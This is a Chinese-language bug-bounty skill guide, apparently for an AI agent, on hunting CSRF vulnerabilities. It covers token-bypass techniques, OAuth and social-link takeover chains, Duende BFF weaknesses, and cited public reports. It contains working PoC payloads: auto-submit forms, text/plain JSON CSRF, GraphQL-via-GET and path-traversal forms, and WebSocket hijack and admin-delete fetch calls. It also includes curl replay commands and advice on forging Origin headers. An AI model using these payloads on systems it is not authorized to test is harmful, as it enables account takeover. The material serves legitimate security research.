---
name: hunt-csrf
description: Hunting skill for csrf vulnerabilities. Built from 18 cited public bug bounty reports including modern variants — SameSite=Lax sibling-subdomain bypass (Argo CD CVE-2024-22424), GraphQL mutations-via-GET (GitLab $3,370), framework-wide CSRF middleware disabled (Stripe Dashboard $5,000), path-traversal CSRF-token bypass (GitHub Enterprise CVE-2022-23732 $10k), Origin-omission bypass (TikTok $2,500), OAuth-state null-byte (Streamlabs), WebSocket CSRF / CSWSH (Coda), default-SameSite email-change → ATO (YoYo Games $400), social-account-link CSRF (HackerOne), JSON-CSRF via text/plain on email-change (TikTok $500). Use when hunting modern CSRF — heavy emphasis on chain-to-ATO patterns.
sources: github, hackerone_public, bugcrowd_public, github_security_advisories
report_count: 18
---

> 仅供文档查阅的简体中文译本，不是运行时提示词，请勿复制回 skills/ 或 commands/ 目录。英文原文：[skills/hunt-csrf/SKILL.md](../../../../skills/hunt-csrf/SKILL.md)

## 捷径：对于 header 校验型 CSRF，原始 HTTP 客户端胜过真实的跨源页面

原始 HTTP 客户端（curl、Burp Repeater、任意脚本客户端）不是浏览器：它会从任意路径发送你设置的任意 `Origin`/`Referer` 头值，并与已认证的 cookie 使用同一连接。许多宣称防御 CSRF 的应用只对传入的 `Origin`/`Referer` 头做朴素的**字符串检查**（是否包含/等于某个预期值？），而非真正的同源强制校验 —— 你可以直接设置该头来满足这项检查，无需实际的跨站投递（托管 HTML 页面、无头浏览器）。对于这一精确模式，这比构建真实的攻击者页面更快、更可靠：

```
POST /profile HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Origin: https://a-domain-the-app-treats-as-trusted-or-attacker-controlled.example
Cookie: <authenticated session>

username=csrf_poc
```

如果某段文字将某个特定的源/域名称指定为“预期”攻击者页面，那个字面值通常正是服务器检查所寻找的 —— 在 `Origin` 中逐字尝试它（若仅用 `Origin` 不生效则回退到 `Referer`）。只有当目标执行了伪造头无法满足的真正 SameSite/fetch 型源强制校验时，才构建真实的跨源页面（实际浏览器投递）。

## 自主测试优先级

**CSRF 只在浏览器可能被诱骗跨站发起的改变状态操作上才有意义。**

**测试流程：**

1. **GET 表单端点**，建立基线并检查存在哪些字段（寻找隐藏的 `csrf_token`、`authenticity_token`、`_token`、`csrfmiddlewaretoken` 字段）。
2. **在不带任何 CSRF token 字段的情况下 POST 该改变状态的操作。** 只发送功能性参数（email、amount 等）。
3. **使用“简单请求”Content-Type** —— `application/x-www-form-urlencoded`、`multipart/form-data` 或 `text/plain` 是跨源表单无需预检即可发送的三种 CORS“简单”内容类型。一个 JSON 端点只有在**服务器拒绝上述类型**时才抗 CSRF —— 如果它也接受 `text/plain` 请求体（很常见），就构造一个能解析为有效 JSON 的 `text/plain` payload（见“通过 text/plain 的 JSON CSRF”一节）。不要因为假设仅 `application/json` 就具有保护作用而跳过 JSON 端点。
4. **如果操作成功（2xx，没有“invalid token”错误）→ CSRF 已确认。**

**高价值目标（按影响排序）：**

- 修改 email/密码 → 账户接管
- 资金转移或支付 → 金融欺诈
- 管理操作（角色分配、用户删除）
- OAuth 社交账户关联 → 持久 ATO

**存在 token 时的 token 绕过技术：**

- 完全省略 token 字段 —— 某些框架只在字段存在时校验，字段缺失时不校验
- 发送空值（`_token=`）—— 某些只校验格式，不校验是否存在
- 从另一个会话复制 token —— 某些 token 未与会话绑定

**范围：** 不要在登录表单（没有可被利用的现有会话）、登出（无真实影响）或只读 GET 端点上测试 CSRF。

---

## 皇冠明珠目标

当 CSRF 触及**具有账户级或财务后果的改变状态操作**时，才具备高价值。最高报酬的目标是：

- **账户接管向量**：OAuth/SSO 流程（RelayState 操纵）、社交账户关联/解除关联（Oculus-Facebook、SocialClub）、暴露 OAuth token 的导入好友功能
- **认证基础设施**：登录 CSRF、通过 CSRF 实现的会话固定、强制账户关联
- **接受跨源 POST 的 API 端点**：JSON API、心跳/活动 API、任何跳过 Content-Type 强制校验的端点
- **第三方集成**：Grafana、监控仪表盘、嵌入式分析 —— 其 CSRF 防护往往滞后
- **社交平台**：Twitter/X 收藏、好友导入、社交图谱变更 —— 高频、已认证且具有真实用户影响的操作

**报酬最高的资产类型：** 核心产品认证流程 > API 网关 > 运行在子域上的第三方集成 > 管理面板。

---

## 攻击面信号

### URL 模式

```
/oauth/authorize?RelayState=
/accounts/link
/import/friends
/api/v*/heartbeat
/api/v*/collect
/monitoring/* (Grafana, Prow, Prometheus)
/auth/saml/callback
/connect/* (social integrations)
```

### 响应头信号

```
# Missing or weak SameSite cookie attributes
Set-Cookie: session=abc123; HttpOnly        # no SameSite = vulnerable
Set-Cookie: session=abc123; SameSite=None   # explicitly allows cross-site

# Missing CSRF headers
# No X-Frame-Options or permissive CORS
Access-Control-Allow-Origin: *
Access-Control-Allow-Credentials: true      # dangerous combo
```

### JS / DOM 模式

```javascript
// Static or predictable CSRF tokens
meta[name="csrf-token"]   // grep if value changes across sessions
authenticity_token        // Rails — check if reused across page loads

// JSON endpoints without Content-Type enforcement
fetch('/api/heartbeat', {method: 'POST', body: JSON.stringify(data)})

// No CSRF token in form at all
<form method="POST" action="/accounts/link">  // no hidden token field
```

### 技术栈信号

- **Rails 应用**：寻找 `authenticity_token` —— 测试它是否每个会话静态不变
- **Django 应用**：检查 `csrfmiddlewaretoken` —— 测试跨用户/跨会话复用
- **Grafana 实例**：CVE-2022-21703 —— 通过 `/api/health` 检查版本
- **SAMLv2/OIDC 流程**：`RelayState` 参数很少被校验
- **Express/Node API**：`/api/*` 路由上常常跳过 CSRF 中间件

---

## 逐步挖掘方法论

1. **映射所有改变状态的端点** —— 爬取已认证会话，筛选 POST/PUT/DELETE/PATCH。记录每个表单和 AJAX 调用。

2. **检查 cookie 的 SameSite 属性** —— 在 DevTools → Application → Cookies 中查看。标记任何没有 `SameSite=Strict` 或 `Lax` 的会话 cookie。

3. **测试 token 的静态性** —— 登录两次（不同会话或无痕模式）。跨以下情景比较 `authenticity_token` / `csrfmiddlewaretoken` / `csrf-token` 值：
   - 同一会话、不同页面加载（应当不同）
   - 同一用户的不同会话
   - 完全不同的用户

4. **测试 token 省略** —— 从 POST 请求中完全移除 CSRF token 字段。如果服务器返回 200，你就有了 CSRF。

5. **测试 token 替换** —— 用来自不同会话的 token 替换。服务器接受即校验失效。

6. **测试 JSON 端点是否可被表单 POST CSRF** —— 检查 Content-Type 是否被强制校验：
   - 向 JSON 端点发送 `application/x-www-form-urlencoded`
   - 发送带 JSON 请求体的 `text/plain`
   - 若被接受，HTML 表单即可跨源触发它

7. **挖掘 OAuth/SSO RelayState** —— 拦截 SAML/OIDC 流程。测试 `RelayState` 是否被校验为同源。注入外部 URL。

8. **检查社交关联流程** —— 每个“连接你的 X 账户”功能。这些通常使用基于重定向的 OAuth，回调上的 CSRF 可关联攻击者的社交账户。

9. **测试子域上的第三方仪表盘** —— Grafana、Kibana、Prometheus。检查版本，应用已知 CVE，测试默认 CSRF 姿态。

10. **构建 PoC HTML 页面** —— 托管在不同源上，触发请求，确认 cookie 被发送且操作被执行。

---

## Payload 与检测模式

### 基础 CSRF PoC（表单 POST）

```html
<html>
<body onload="document.forms[0].submit()">
  <form method="POST" action="https://target.com/api/v1/account/link">
    <input type="hidden" name="provider" value="attacker_account_id" />
    <input type="hidden" name="token" value="oauth_token_here" />
  </form>
</body>
</html>
```

### 通过 text/plain 的 JSON CSRF（绕过 Content-Type 检查）

```html
<html>
<body onload="document.forms[0].submit()">
  <form method="POST" action="https://target.com/api/heartbeat"
        enctype="text/plain">
    <!-- browser sends: {"status":"ok","x":"=padding"} -->
    <input type="hidden" name='{"status":"ok","x":"' value='padding"}' />
  </form>
</body>
</html>
```

### curl：测试 CSRF token 省略

```bash
# Capture a valid request, then replay without token
curl -s -X POST https://target.com/settings/email \
  -H "Cookie: session=YOUR_SESSION" \
  -d "email=attacker@evil.com" \
  -v 2>&1 | grep -E "HTTP|location|error"
```

### curl：测试跨会话 token 复用

```bash
# Get token from session A
TOKEN_A=$(curl -s https://target.com/settings -H "Cookie: session=SESSION_A" \
  | grep -oP 'authenticity_token[^"]*value="\K[^"]+')

# Use token A in session B's request
curl -s -X POST https://target.com/settings/update \
  -H "Cookie: session=SESSION_B" \
  -d "authenticity_token=$TOKEN_A&email=test@test.com" \
  -v
```

### 用于侦察的 Grep 模式

```bash
# Find CSRF token fields in HTML responses
grep -Eo 'name="(csrf|_token|authenticity_token|csrfmiddlewaretoken)"[^>]*value="[^"]+"'

# Find forms without CSRF tokens
grep -B5 -A20 '<form method="[Pp][Oo][Ss][Tt]"' response.html | grep -L "csrf\|token\|nonce"

# Check SameSite in response headers
curl -sI https://target.com/login | grep -i "set-cookie"

# Find RelayState parameters
grep -r "RelayState" --include="*.js" .
```

### Grafana CVE-2022-21703 版本检查

```bash
curl -s https://monitoring.target.com/api/health | jq '.version'
# Vulnerable: < 8.3.5, < 8.4.3, < 7.5.15
```

---

## 常见根因

1. **每个会话静态的 CSRF token** —— 开发者在登录时生成一个 token 并重复使用。Airbnb 漏洞：`authenticity_token` 在同一会话的所有页面加载中完全相同，极易泄露。

2. **token 未绑定用户身份** —— token 在服务器范围内有效或按计划轮换，而非按用户/会话。Mozilla 漏洞：`csrftoken` 可跨用户复用。

3. **“次要”端点缺失 token** —— 开发者保护登录/注册，却忘记 API 端点、导入流程或 webhook 处理器。

4. **JSON API 的安全性假设** —— 认为 `Content-Type: application/json` 可防止 CSRF。它确实可通过 CORS 预检做到 —— 除非服务器还接受 `text/plain` 或 `application/x-www-form-urlencoded`。

5. **为跨站嵌入设置 SameSite=None** —— 开发者设置 `SameSite=None` 以支持 iframe 嵌入或第三方集成，无意中重新启用了 CSRF。

6. **未校验 OAuth RelayState** —— 开发者实现 SAML/OIDC 时将 `RelayState` 视为重定向提示，而非需要密码学绑定的 CSRF 状态参数。

7. **框架配置错误** —— Django/Rails 中 `/api/*` 路由排除了 CSRF 中间件，因为“API 客户端不需要”，但基于浏览器的 JS 客户端需要。

8. **第三方软件默认配置** —— Grafana、Kibana、Jenkins 的旧版本随附薄弱或无 CSRF 保护；团队不打补丁也不检查。

---

## 绕过技术

### 防御：SameSite=Lax cookie

**绕过：** 顶层导航的 GET 请求仍有效。如果敏感操作可通过 GET 触发（或重定向链将 POST→GET 转换），Lax 无法保护它。此外：子域仍可为父域设置 cookie。

### 防御：存在 CSRF token

**绕过：**

- token 每个会话静态 —— 通过 XSS、Referer 泄露或缓存页面窃取
- 服务器端未校验 token —— 直接移除再试
- token 只按长度/格式校验 —— 提交伪造但格式正确的值
- token 绑定会话但会话可预测

### 防御：强制 `Content-Type: application/json`

**绕过：** 使用 `text/plain` enctype，配合精心构造的表单输入名以产生有效 JSON。服务器收到 JSON 请求体，跳过 CORS 预检。

### 防御：Referer/Origin 头检查

**绕过：**

- 空 Origin：使用沙箱 iframe（`<iframe sandbox="allow-scripts allow-forms">`）
- 子域绕过：若 `*.target.com` 受信任且你在任意子域上有 XSS
- Referer 剥离：HTTPS→HTTP 转换会剥离 Referer 头
- 弱匹配：`target.com.evil.com` 通过朴素的字符串匹配

### 防御：双提交 cookie 模式

**绕过：** 若攻击者能设置 cookie（子域接管、通过 HTTP 注入 cookie），他们可将 cookie 与表单字段同时设置为匹配的攻击者控制值。

### 防御：自定义请求头（例如 `X-Requested-With`）

**绕过：** 简单请求（表单 POST、`text/plain`）不触发预检且无法设置自定义头 —— 但某些服务器只检查头的*存在性*而非值，且某些框架接受不带该头的请求。

---

### 通过自定义 scheme 深链的移动应用 CSRF

CSRF 并非仅限浏览器。对于拥有移动应用的目标，枚举导出的深链 / 自定义 scheme 处理器（Android manifest / iOS `Info.plist` 中的 `scheme://action`），并测试打开它是否会在无 CSRF token 的情况下利用应用的常驻会话执行改变状态的操作（关注、关联、购买）——可通过普通链接或二维码投递给受害者。已公开披露：reports/583987、reports/805073。

## Gate 0 验证

1. **攻击者现在能做什么？** —— 攻击者必须能够代表受害者触发特定的改变状态操作（账户关联、邮箱变更、数据删除、社交关联），且受害者除访问 URL 或页面外无需任何交互。

2. **受害者失去了什么？** —— 识别具体危害：账户访问权（ATO）、数据暴露、财务损失、声誉损害。“缺少 CSRF token”不是影响 —— “攻击者可将自己的 Oculus 账户关联到受害者的 Facebook 账户，从而获得完整资料访问权”才是影响。

3. **能否从零开始 10 分钟内复现？** —— 你必须能够：(a) 创建攻击者和受害者账户，(b) 托管静态 HTML PoC，(c) 让受害者访问 PoC，(d) 确认操作在受害者账户中执行 —— 全部在 10 分钟内完成且无额外前提条件。

---

## 真实影响示例

### 场景 1：通过“导入好友”实现社交账户接管（Rockstar Games）

攻击者构造了一个针对“Import Friends”OAuth 集成的恶意页面。当已认证的 SocialClub 用户访问该页面时，CSRF 触发 OAuth token 交换，使用攻击者控制的社交账户。受害者的 SocialClub 账户被永久关联到攻击者的 Facebook/社交身份，使攻击者可在受害者不知情的情况下获得完全账户访问权。由于存在完整的账户失陷路径，评为高严重性。

### 场景 2：通过 Oculus 集成 CSRF 劫持 Facebook 账户

在 Oculus-Facebook 账户关联过程中，OAuth 回调缺少恰当的 CSRF state 校验。攻击者可构造一个 URL，当已认证且已启动 Oculus 关联流程的 Facebook 用户加载它时，会将攻击者的 Oculus 设备凭据关联到受害者的 Facebook 账户。攻击者随后可通过 Oculus 应用持久访问受害者的 Facebook 个人资料。该攻击仅要求受害者在登录 Facebook 状态下点击某个链接。

### 场景 3：心跳/活动跟踪上的 JSON API CSRF

开发者认为接受 `application/json` 的 POST 端点天然抗 CSRF。研究人员构造了一个 HTML 表单，使用 `enctype="text/plain"`，其输入名设计为在提交时产生语法有效的 JSON。浏览器跨源发送请求而未经预检（无自定义头，`text/plain` 是简单请求），cookie 被附带，服务器将 JSON 请求体当作合法内容处理 —— 从而在受害者账户身份下静默记录攻击者控制的活动数据。

---

## 已公开披露报告引用（回填 +5 —— 2020-2024）

以下真实、经核实的漏洞赏金 / 协调披露案例扩展了本技能。其中四个案例将 CSRF 串联为完整 ATO；五个均为现代案例（SameSite 时代）。

11. **Argo CD —— 通过兄弟子域绕过 SameSite=Lax + Content-Type 滥用（CVE-2024-22424）** ([GHSA-92mw-q256-5vwg](https://github.com/argoproj/argo-cd/security/advisories/GHSA-92mw-q256-5vwg) · [分析文章](https://blog.calif.io/p/argo-cd-csrf))
    - 子类：SameSite=None/Lax 配置错误链 —— 同父域绕过 + 缺失 Content-Type 强制校验的 JSON CSRF
    - Payload：托管在 `marketing.victim.com`，目标 `argocd.internal.victim.com` → `fetch('https://argocd.internal.victim.com/api/v1/applications', {method:'POST', credentials:'include', body:'{"metadata":{"name":"pwn"},"spec":{"source":{"repoURL":"https://attacker/manifest.git"}}}'})`
    - 根因：Argo CD 未强制 `Content-Type: application/json`，且当攻击者控制共享父域的任意兄弟子域时 SameSite=Lax 形同虚设
    - 年份：2023 年报告，2024 年 1 月修复于 2.7.16/2.8.8/2.9.4

12. **GitLab —— 通过 GET 转换的 mutation 实现 `/api/graphql` 上的 CSRF** ([H1 #1122408](https://hackerone.com/reports/1122408))
    - 子类：改变状态的 GET 端点（通过 GET 请求执行 GraphQL mutation）
    - Payload：`<img src="https://gitlab.com/api/graphql?query=mutation{createSnippet(input:{title:%22x%22,visibilityLevel:public,content:%22pwn%22}){snippet{id}}}">`
    - 根因：当 HTTP 方法为 GET 时后端跳过 `X-CSRF-Token` 校验；GraphQL 接受通过 `?query=mutation{...}` 查询字符串发起的 mutation
    - 年份：2021 —— **$3,370**

13. **Stripe Dashboard —— 代码变更禁用 CSRF 中间件** ([H1 #1483327](https://hackerone.com/reports/1483327))
    - 子类：框架配置错误 —— 中间件全局停用
    - Payload：`<form method="POST" action="https://dashboard.stripe.com/account/settings" enctype="text/plain"><input name='{"business_name":"pwned","x":"' value='"}'></form>` + 自动提交脚本
    - 根因：2022-02-14 的部署无意中关闭了所有 Stripe Dashboard 端点的 CSRF 中间件
    - 年份：2022 —— **$5,000**（$2,500 × 2 名研究人员）

14. **GitHub Enterprise Server —— 通过路径遍历绕过 CSRF（CVE-2022-23732）** ([H1 #1497169](https://hackerone.com/reports/1497169))
    - 子类：CSRF token 校验绕过（路径遍历将请求偷带过 token 检查）
    - Payload：`<form method=POST action="https://ghes.victim.com/setup/api/start/..%2f..%2fadmin%2fusers"><input name=login value=attacker></form>`
    - 根因：路由器以遍历后的路径匹配执行，却以遍历前的路径确定 CSRF 保护范围，因此受保护端点在无有效 token 的情况下被到达
    - 年份：2022 —— **$10,000**

15. **HackerOne 自身 —— 社交账户关联上的 CSRF → ATO** ([H1 #1727221](https://hackerone.com/reports/1727221))
    - 子类：账户关联 CSRF（社交提供商绑定缺少 state 绑定）
    - Payload：`<img src="https://hackerone.com/users/social_accounts/google?code=ATTACKER_CODE&state=PREDICTABLE">` —— 受害者浏览器完成攻击者发起的关联流程
    - 根因：绑定到 OAuth 关联回调的 token 要么在多次尝试之间被复用，要么未与用户绑定，因此攻击者发出的关联回调在受害者会话上被接受 —— 攻击者的 Google 账户成为有效登录途径 = ATO
    - 年份：2022 —— HackerOne 自身项目范围内为 informational，但有公开 PoC

---

## Duende BFF —— 角色分区的防伪（2024-2026 攻击面）

Duende BFF（IdentityServer4 的商业后继者）是面向 SPA 的经典 ASP.NET Core BFF 库。其防伪原语**非标准且不绑定用户**：Duende 不像 ASP.NET Core 的每会话/每用户双提交 token，而是只要求每个 BFF 映射的端点上都存在**静态头 `X-CSRF: 1`**。该头的值对所有调用者都相同；它的存在只是为了对跨源调用强制 CORS 预检。这将 CSRF 防御坍缩为“同源 + 存在会话 cookie”——当一个 BFF 服务多个权限分区时，会产生若干截然不同的攻击模式。

**架构入门：** 浏览器↔BFF 通过加密的 HttpOnly 会话 cookie（默认 `.AspNetCore.Cookies`）认证；BFF↔API 使用服务端缓存的 OAuth token。通过 `MapBffManagementEndpoints` / `MapRemoteBffApiEndpoint` / `MapBffApiEndpoint` 注册的端点强制 `X-CSRF: 1` 和会话存在 —— 别无其他。（[docs.duendesoftware.com/bff](https://docs.duendesoftware.com/bff/)，[Duende 博客 2025 年 3 月](https://duendesoftware.com/blog/20250325-understanding-antiforgery-in-aspnetcore)）

### 攻击类别 1 —— `X-CSRF: 1` 不绑定用户，因此跨角色重放可在同源成功

当单个 BFF 同时服务 `/admin/*` 和 `/user/*` 分区时，防伪原语无法区分角色 A 与角色 B。任何同源脚本只要能发出带 `X-CSRF: 1` 的 XHR 并携带受害者会话 cookie，若受害者拥有 admin 角色，就能到达 admin 端点。原生 ASP.NET Core 防伪（将 token 绑定到 `HttpContext.User.Identity.Name` 并在身份变更时拒绝）在此处做法正确；Duende BFF 则不然。（[docs.duendesoftware.com/bff/fundamentals/options](https://docs.duendesoftware.com/bff/fundamentals/options/)）

**Payload 形态：** 从已登录的低权限会话执行 `fetch('/bff/admin/users/delete?id=42', {credentials:'include', headers:{'X-CSRF':'1'}})` —— 若受害者的会话恰好持有 admin 角色，且攻击者能在同源落地任意脚本（self-XSS、子域接管 JS、依赖混淆），则成功。

### 攻击类别 2 —— SignalR/WebSocket 豁免（`/negotiate` 捷径）

浏览器 WebSocket 无法发送自定义头，因此 `X-CSRF: 1` 无法在升级请求上强制。开发者通常会把 **SignalR hub 路径从 BFF 防伪中排除**（`MapHub<X>().DisableAntiforgery()` 或将它们注册为非 BFF 端点）来绕过此限制。一旦排除，任意同站源（包括被接管的兄弟子域或存储型 XSS 页面）都能携带常驻会话 cookie 打开 WS → CSRF-over-WebSocket 调用会变更状态的 hub 方法。

**Payload 形态：** 跨源页面打开 `new WebSocket("wss://bff.example.com/hubs/admin")` —— 浏览器发送会话 cookie，无需 `X-CSRF`，攻击者通过标准 SignalR JSON 帧调用 `DeleteUser(id)`。（[DuendeArchive/Support#972](https://github.com/DuendeArchive/Support/issues/972)，[learn.microsoft.com/aspnet/core/signalr/security](https://learn.microsoft.com/en-us/aspnet/core/signalr/security)）

### 攻击类别 3 —— Cookie 域通配使子域接管变成会话固定

BFF 会话 cookie 默认仅限主机（host-only），但开发者常通过 `options.Cookie.Domain = ".example.com"` 覆盖以在 `app.example.com` 和 `admin.example.com` 之间共享登录。这会丢掉 `__Host-` 前缀保护。接管 `legacy.example.com`（CNAME 指向已停用的 Heroku/S3）→ 设置 `Set-Cookie: .AspNetCore.Cookies=<attacker_session>; Domain=.example.com` → 受害者访问 `app.example.com` 时携带攻击者的会话 = 会话固定 ATO。（[nestenius.se BFF cookie 加固](https://nestenius.se/net/bff-in-asp-net-core-3-the-bff-pattern-explained/)）

### 证据强度

截至 2026-05，尚不存在直接针对 Duende.BFF 的 CVE。上述三个类别是**设计层面/已记录行为**，只有在与共存的原始能力（同源脚本执行、SignalR 豁免或子域接管）配对时才会成为实际发现项。报告严重性应侧重利用链的业务影响，而非 CVE 引用。Duende 生态中已确认的相邻 CVE：CVE-2025-26620（`Duende.AccessTokenManagement` 竞态）、CVE-2024-51987（`Duende.AccessTokenManagement.OpenIdConnect` 刷新后 token 错误）、CVE-2024-39694（`Duende.IdentityServer` 开放重定向）。（[GitHub 上的 Duende 公告](https://github.com/advisories?query=duende)）

### 挖掘检查清单

1. `curl https://target/bff/user -H 'X-CSRF: 1' -b '<session>'` —— 导出完整 claim 集，包括内部 ID、角色名、租户 ID（本身即是信息泄露）。
2. 检查 `/bff/login` 回调上的 `Set-Cookie` —— 标记 `Domain=` 属性（对比 `__Host-` 前缀）；标记缺失的 `Secure`/`HttpOnly`。
3. 从低权限会话重放 admin 分区的 POST 并带上 `X-CSRF: 1`，确认没有按角色的 token 绑定。
4. 枚举 SignalR/WS hub（`/hubs/*`、`/signalr/*`）—— 在不带 `X-CSRF` 的情况下打开；若返回 101 Switching Protocols，则 CSWSH 式攻击可行。
5. 若 BFF cookie 带有 `Domain=.example.com`，对任意 `*.example.com` 做子域清点 + DNS 接管扫描。

---

## 相关技能与利用链

- **`hunt-xss`** —— 受信任源上的任何 XSS 都会立即瓦解 CSRF 防御（token、SameSite、Origin 检查）。利用链原语：XSS 读取 `meta[name=csrf-token]` 值，并以同源 fetch 携带攻击者 payload 请求 `/accounts/email` → 攻击者页面通过 postMessage 触发存储型 XSS 执行状态变更，实现一键 ATO。
- **`hunt-auth-bypass`** —— CSRF 与认证绕过原语结合，可让攻击者侧脚本执行本应需要二次认证的状态变更。利用链原语：`/settings/password` 上的 CSRF 到达一个跳过重新认证检查的端点 → 密码变更在受害者从未输入当前密码的情况下执行 → ATO。
- **`hunt-oauth`** —— OAuth/SAML 的 `state`/`RelayState` 在结构上就是 CSRF token；此处缺失校验即为账户关联 CSRF。利用链原语：攻击者在自己的账户上发起 OAuth，将 `/callback?code=X&state=` URL 发给受害者 → 受害者已登录的浏览器完成关联 → 攻击者的社交身份现在控制受害者账户。
- **`security-arsenal`** —— 在从零编写之前先取用 CSRF PoC 模板（表单 POST、`enctype=text/plain` JSON、沙箱 iframe 空源、base64 multipart 绕过）；以及针对 Origin/Referer 检查的 WAF 绕过头变体。
- **`triage-validation`** —— 在提交登出端点或任何无状态变更后果的操作上的 CSRF 之前，先运行 Pre-Severity Gate —— 那些是典型的 N/A 陷阱。确认受害者确实失去某些东西（账户访问权、金钱、数据），而不只是“一个请求被执行了”。
